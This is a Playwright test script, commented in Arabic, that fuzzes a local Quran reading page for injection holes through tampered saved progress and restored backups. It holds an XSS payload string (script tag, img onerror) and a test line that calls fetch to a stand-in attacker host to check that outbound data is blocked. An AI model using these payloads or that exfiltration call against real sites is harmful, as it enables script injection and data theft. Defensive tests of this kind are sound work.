/* هجوم على الصفحات: ملفات وروابط ونسخ خبيثة، ثم الضغط على كل زر، ونبحث عن أي وسم أو سكربت دخل.
   node tools/attack-pages.mjs [اسم الصفحة]     يحتاج playwright */
import { createRequire } from 'node:module';
import { existsSync, readFileSync } from 'node:fs';
import http from 'node:http';
const { chromium } = createRequire(import.meta.url)('playwright');
const root = new URL('../', import.meta.url), PWN = `"'\`><x-pwn></x-pwn><img src=x onerror=window.__pwn=1><script>window.__pwn=1</script>`;
const srv = http.createServer((q, r) => { if (/^\/quran-pics\/((?:(?:i3|t3|ts|th)\/)?[a-z0-9_]+)\.webp$/.test(q.url)) { r.writeHead(200, { 'content-type': 'image/webp' }); return r.end(readFileSync(new URL('.' + q.url, root))); } const f = new URL('.' + q.url.split('?')[0], root), y = /^\/(quran)\.html$/.test(q.url.split('?')[0]) && existsSync(f); r.writeHead(y ? 200 : 404, { 'content-type': 'text/html; charset=utf-8' }); r.end(y ? readFileSync(f) : ''); }).listen(0); await new Promise((r) => srv.once('listening', r));
const B = `http://localhost:${srv.address().port}/`, b = await chromium.launch(), res = [];
const ok = (name, pass, got = '') => { res.push(!!pass); console.log((pass ? '  ok   ' : '  HOLE ') + name + (pass ? '' : '   -> ' + String(got).slice(0, 300))); };
async function open(path, init, arg) {
  const c = await b.newContext({ locale: 'ar-SA', viewport: { width: 420, height: 860 } }), p = await c.newPage(); p.errs = []; p.pop = [];
  await c.route((u) => !String(u).startsWith(B) && !/^(blob|data):/.test(String(u)), (r) => r.abort());
  p.on('pageerror', (e) => p.errs.push(e.message)); p.on('dialog', (d) => d.accept().catch(() => 0)); c.on('page', (x) => { if (x !== p) p.pop.push(x); });
  await p.addInitScript(() => { window.__in = []; const look = () => { if (document.querySelector('x-pwn')) window.__in.push(document.querySelector('x-pwn').parentElement.outerHTML.slice(0, 200)); document.querySelectorAll('a[href],iframe[src],form[action]').forEach((e) => { if (/^\s*(javascript|vbscript|data:text)/i.test(e.getAttribute('href') || e.getAttribute('src') || e.getAttribute('action') || '')) window.__in.push('link ' + e.outerHTML.slice(0, 120)); }); }; new MutationObserver(look).observe(document, { childList: true, subtree: true, attributes: true, attributeFilter: ['href', 'src'] }); });
  if (init) await p.addInitScript(init, arg); await p.goto(B + path); await p.waitForTimeout(150); return p;
}
const hurt = async (p) => { const x = []; for (const q of [p, ...p.pop]) { try { x.push(...(await q.evaluate(() => [...(window.__in || []), ...(document.querySelector('x-pwn') ? ['x-pwn in ' + location.protocol] : []), ...(window.__pwn ? ['script ran'] : [])]))); } catch { /* أغلقت */ } } return x; };
/* يضغط على كل ما يضغط، ويدخل النوافذ التي تفتح */
const press = (p, rounds = 3) => p.evaluate(async (rounds) => {
  const seen = new Set(); for (let r = 0; r < rounds; r++) { for (let i = 0; i < 70; i++) { const top = [...document.querySelectorAll('dialog[open],.overlay')].pop() || document, e = [...top.querySelectorAll('button,[data-a],[data-tab],[data-client],summary')].find((e) => { const k = e.outerHTML.slice(0, 160); return !seen.has(k) && !/print|download/i.test(k); }); if (!e) { if (top === document) break; document.querySelectorAll('dialog[open]').forEach((d) => d.close()); document.querySelectorAll('.overlay').forEach((d) => d.remove()); continue; } seen.add(e.outerHTML.slice(0, 160)); try { e.click(); } catch { /* */ } await new Promise((z) => setTimeout(z, 4)); } document.querySelectorAll('dialog[open]').forEach((d) => d.close()); } return seen.size;
}, rounds);
const evil = `(o, W, keep) => { const f = (x, k, d) => { if (d > 12) return x; if (typeof x === 'string') return keep.includes(k) ? x : W; if (typeof x === 'number' || typeof x === 'boolean' || x == null) return keep.includes(k) ? x : W; if (Array.isArray(x)) return [...x.map((v) => f(v, k, d + 1)), W, { [W]: W }]; const y = {}; for (const z in x) y[z] = f(x[z], z, d + 1); y[W] = W; return y; }; return f(o, '', 0); }`;
const want = (n) => existsSync(new URL('./' + n + '.html', root)) && (!process.argv[2] || process.argv[2] === n);

if (want('quran')) {
  const base = { done: { 1: '2026-01-01' }, cards: { '1:1': { d: '2026-01-01', n: 1 } }, notes: { 1: 'x' }, acts: { 1: 'x' }, mins: { '2026-01-01': 5 }, rec: 'x', fs: 1, at: 9e15, mode: 'day', eve: true, dim: 1, rs: 1, goal: 5, min: 10, hif: { 1: 1 }, when: 'x', seen: true, prog: { id: 1, step: 2 } };
  const walk = async (q) => { let c = 0; for (let i = 0; i < 6; i++) { await q.evaluate((i) => { const l = [...document.querySelectorAll('nav [data-tab]')]; if (l.length) l[i % l.length].click(); }, i); c += await press(q, 2); } return c; };
  for (const [n, keep] of [['every field', []], ['dates and numbers kept', ['done', 'cards', 'd', 'n', 'mins', 'fs', 'at', 'rs', 'goal', 'min', 'prog', 'step', 'seen']]]) {
    const q0 = await open('quran.html', (t) => localStorage.setItem('ashr-v1', t), JSON.stringify({ done: {}, cards: {}, notes: {}, acts: {}, mins: {}, seen: true, at: 1 })), s = await q0.evaluate(`(${evil})(${JSON.stringify(base)}, ${JSON.stringify(PWN)}, ${JSON.stringify(keep)})`); const how = { 'restored text': async () => { await q0.evaluate((t) => { document.querySelector('[data-panel]').click(); document.getElementById('bk').value = t; document.querySelector('[data-restore]').click(); document.querySelector('dialog').close(); }, JSON.stringify(s)); return q0; }, 'stored on the device': () => open('quran.html', (t) => localStorage.setItem('ashr-v1', t), JSON.stringify(s)) };
    for (const [h, f] of Object.entries(how)) { const q = await f(), c = await walk(q), x = await hurt(q); ok(`quran: evil progress ${h}, ${n}, ${c} buttons`, !x.length, x.join(' | ')); const e0 = q.errs.join(' '); await q.reload(); await q.waitForTimeout(200); ok('quran: opens again after it', await q.evaluate(() => document.querySelector('#app').children.length > 0 && !/NaN|undefined/.test(document.querySelector('#app').innerText)), e0 + ' ' + q.errs.join(' ')); await q.context().close(); }
  }
  { const q = await open('quran.html'); await q.evaluate(() => { const t = document.createElement('script'); t.textContent = 'window.__pwn=1'; document.body.append(t); fetch('https://attacker.example').catch(() => { window.__blocked = 1; }); }); await q.waitForTimeout(200); ok('quran: no foreign script, no data out', await q.evaluate(() => !window.__pwn && window.__blocked === 1)); await q.context().close(); }
}
await b.close(); srv.close(); const bad = res.filter((x) => !x).length; console.log(`\n${res.length} attacks, ${bad} got through`); process.exit(bad ? 1 : 0);
